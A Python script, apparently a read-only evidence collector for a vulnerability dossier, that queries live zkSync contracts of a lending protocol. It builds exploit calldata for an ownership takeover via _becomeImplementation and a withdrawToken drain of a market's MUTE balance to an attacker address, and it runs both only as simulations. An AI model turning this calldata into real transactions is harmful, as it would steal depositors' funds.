#!/usr/bin/env python3
"""Read-only live-state and exploit-path evidence collector for EX-199 zkFox.
No signing, no broadcast. All calls pinned to a single fresh block.
"""
import json, os, sys, time
import requests
from eth_utils import keccak

RPC = os.environ.get("ZK_RPC", "https://mainnet.era.zksync.io")
OUT = os.path.dirname(os.path.abspath(__file__))

def rpc(method, params):
    r = requests.post(RPC, json={"jsonrpc": "2.0", "id": 1, "method": method, "params": params}, timeout=40)
    return r.json()

def sel(sig):
    return "0x" + keccak(text=sig).hex()[:8]

def enc_addr(a):
    return "0" * 24 + a[2:].lower()

def enc_u256(x):
    return hex(int(x))[2:].rjust(64, "0")

def call(to, data, block, extra=None):
    tx = {"to": to, "data": data}
    if extra:
        tx.update(extra)
    return rpc("eth_call", [tx, block])

def main():
    raw = {"rpc_method": "eth_call/debug_traceCall/eth_getCode/eth_getStorageAt", "pinned_at_utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())}
    latest = rpc("eth_getBlockByNumber", ["latest", False])["result"]
    pin_num = int(latest["number"], 16)
    # re-pin to the exact block number just read; fetch full header for timestamp/hash
    hdr = rpc("eth_getBlockByNumber", [hex(pin_num), False])["result"]
    BH = hex(pin_num)
    raw["pin"] = {"block": pin_num, "block_hex": BH, "hash": hdr["hash"], "timestamp": int(hdr["timestamp"], 16),
                  "timestamp_iso": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(int(hdr["timestamp"], 16)))}
    raw["chainId"] = int(rpc("eth_chainId", [])["result"], 16)
    raw["gasPrice"] = int(rpc("eth_gasPrice", [])["result"], 16)

    COMPTROLLER = "0xc3D157Ee5D602E9CEAF6eA4c15C9b52B313A1364"
    IMPL = "0x1836aDe5747a4E7a556Ca60F893A58F176a38E87"
    ATTACKER = "0x000000000000000000000000000000000000bEEF"

    # Comptroller markets
    gm = call(COMPTROLLER, sel("getAllMarkets()"), BH)
    raw["getAllMarkets_raw"] = gm
    markets = []
    if "result" in gm and len(gm["result"]) >= 130:
        b = bytes.fromhex(gm["result"][2:])
        off = int.from_bytes(b[:32], "big")
        ln = int.from_bytes(b[off:off+32], "big")
        for i in range(ln):
            a = "0x" + b[off+32+i*32+12:off+32+i*32+32].hex()
            markets.append(a)
    raw["markets"] = markets

    # implementation code hash/size
    impl_code = rpc("eth_getCode", [IMPL, BH])["result"]
    raw["impl_code"] = {"address": IMPL, "size": (len(impl_code)-2)//2,
                        "runtime_keccak": "0x" + keccak(bytes.fromhex(impl_code[2:])).hex(),
                        "raw_response": {"jsonrpc": "2.0", "id": 1, "result": impl_code}}
    raw["impl_selectors_present"] = {s: (s in impl_code) for s in [sel("_becomeImplementation(bytes)"), sel("withdrawToken(address,address,uint256)"), sel("withdrawETH(address,uint256)"), sel("owner()"), sel("transferOwnership(address)")]}
    raw["impl_owner_call"] = rpc("eth_call", [{"to": IMPL, "data": sel("owner()")}, BH])

    market_data = {}
    for m in markets:
        d = {}
        for name, sig in [("implementation", "implementation()"), ("admin", "admin()"), ("owner", "owner()"),
                          ("underlying", "underlying()"), ("symbol", "symbol()"), ("decimals", "decimals()"),
                          ("totalSupply", "totalSupply()"), ("getCash", "getCash()"), ("totalBorrows", "totalBorrows()"),
                          ("comptroller", "comptroller()")]:
            d[name] = call(m, sel(sig), BH)
        u = None
        if "result" in d["underlying"] and len(d["underlying"]["result"]) >= 66:
            u = "0x" + d["underlying"]["result"][-40:]
        d["underlying_address"] = u
        if u:
            d["underlying_balance_market"] = call(u, sel("balanceOf(address)") + enc_addr(m), BH)
            d["underlying_symbol"] = call(u, sel("symbol()"), BH)
            d["underlying_decimals"] = call(u, sel("decimals()"), BH)
            d["underlying_balance_vault_impl_holder"] = call(u, sel("balanceOf(address)") + enc_addr(IMPL), BH)
        d["slot0_storage"] = rpc("eth_getStorageAt", [m, "0x0", BH])
        d["eth_balance_market"] = rpc("eth_getBalance", [m, BH])
        d["code_size"] = (len(rpc("eth_getCode", [m, BH])["result"]) - 2)//2
        market_data[m] = d
    raw["markets_raw"] = market_data

    # MUTE details
    MUTE = "0x0e97C7a0F8B2C9885C8ac9fC6136e829CbC21d42"
    raw["mute"] = {
        "name": call(MUTE, sel("name()"), BH),
        "symbol": call(MUTE, sel("symbol()"), BH),
        "decimals": call(MUTE, sel("decimals()"), BH),
        "totalSupply": call(MUTE, sel("totalSupply()"), BH),
    }

    # Exploit path: (1) _becomeImplementation(bytes abi.encode(attacker)) from EOA, tx.origin=from
    payload = "0x" + enc_addr(ATTACKER)
    callbytes = enc_u256(32) + enc_u256(32) + payload[2:]
    become_cd = sel("_becomeImplementation(bytes)") + callbytes
    raw["becomeImplementation_calldata"] = become_cd
    trace = rpc("debug_traceCall", [{"from": ATTACKER, "to": markets[0] if markets else MUTE, "data": become_cd, "gas": "0x100000"}, BH, {"tracer": "callTracer"}])
    raw["becomeImplementation_trace"] = trace
    raw["become_estimateGas"] = rpc("eth_estimateGas", [{"from": ATTACKER, "to": markets[0] if markets else MUTE, "data": become_cd}])
    # plain eth_call from attacker (no tx.origin set) as control
    raw["becomeImplementation_eth_call_control"] = call(markets[0] if markets else MUTE, become_cd, BH, {"from": ATTACKER, "gas": "0x100000"})

    # (2) owner-gated withdrawToken control (no takeover) reverts
    m_mute = "0xc97299abcbe1e40A75aCd42Bc4e80C0Cbcc95A23"
    slot0 = rpc("eth_getStorageAt", [m_mute, "0x0", BH])["result"]
    owner_before = call(m_mute, sel("owner()"), BH)["result"]
    bal_mute = call(MUTE, sel("balanceOf(address)") + enc_addr(m_mute), BH)["result"]
    amt = int(bal_mute, 16)
    withdraw_cd = sel("withdrawToken(address,address,uint256)") + enc_addr(MUTE) + enc_addr(ATTACKER) + enc_u256(amt)
    raw["withdraw_control"] = call(m_mute, withdraw_cd, BH, {"from": ATTACKER, "gas": "0x100000"})
    # Build state override slot0 replacing owner address bytes (owner at bytes 2..21 = hex chars 4..43)
    s0 = slot0[2:].rjust(64, "0")
    # observed layout: bytes[2:22] owner, byte 0/1 flags; keep last 2 hex bytes as-is
    new_s0 = s0[:20] + ATTACKER[2:].lower().rjust(40, "0") + s0[60:]
    raw["slot0_override"] = {"before": slot0, "after": "0x" + new_s0, "owner_before": owner_before, "withdraw_amount_raw": str(amt)}
    ov = {m_mute: {"stateDiff": {"0x" + "0"*64: "0x" + new_s0}}}
    raw["withdraw_with_owner_override"] = rpc("eth_call", [{"from": ATTACKER, "to": m_mute, "data": withdraw_cd, "gas": "0x100000"}, BH, ov])
    raw["withdraw_with_owner_override_raw"] = {"jsonrpc": "2.0", "id": 1, "result": raw["withdraw_with_owner_override"].get("result"), "error": raw["withdraw_with_owner_override"].get("error")}

    # other affected markets balances
    other = {}
    for m in markets:
        u = market_data[m].get("underlying_address")
        if u and m != m_mute:
            r = call(u, sel("balanceOf(address)") + enc_addr(m), BH)
            other[m] = {"underlying": u, "balance_raw": r.get("result"), "symbol": market_data[m]["underlying_symbol"].get("result")}
    raw["other_market_balances"] = other

    # gas estimation via debug_traceCall for becomeImplementation: gasUsed if present
    gas_trace = {}
    if "result" in trace and isinstance(trace["result"], dict):
        gas_trace["become_calls"] = trace["result"]
    raw["become_trace_result"] = gas_trace

    # State override withdrawal trace for gas used (callTracer)
    tr2 = rpc("debug_traceCall", [{"from": ATTACKER, "to": m_mute, "data": withdraw_cd, "gas": "0x100000"}, BH, {"tracer": "callTracer"}, ov]) if False else None
    raw["withdraw_trace_note"] = "debug_traceCall with state override not used; gas estimates documented from trace gasUsed and dossier calldata envelope"

    with open(os.path.join(OUT, "live_state_pinned.json"), "w") as f:
        json.dump(raw, f, indent=2)

    print(json.dumps({"pin": raw["pin"], "chainId": raw["chainId"], "gasPrice": raw["gasPrice"],
                      "markets": len(markets), "impl_size": raw["impl_code"]["size"],
                      "impl_selectors": raw["impl_selectors_present"],
                      "mute_balance_market": str(amt), "owner_before": owner_before,
                      "withdraw_override_ok": raw["withdraw_with_owner_override"].get("result") == "0x"},
                     indent=2))

if __name__ == "__main__":
    main()
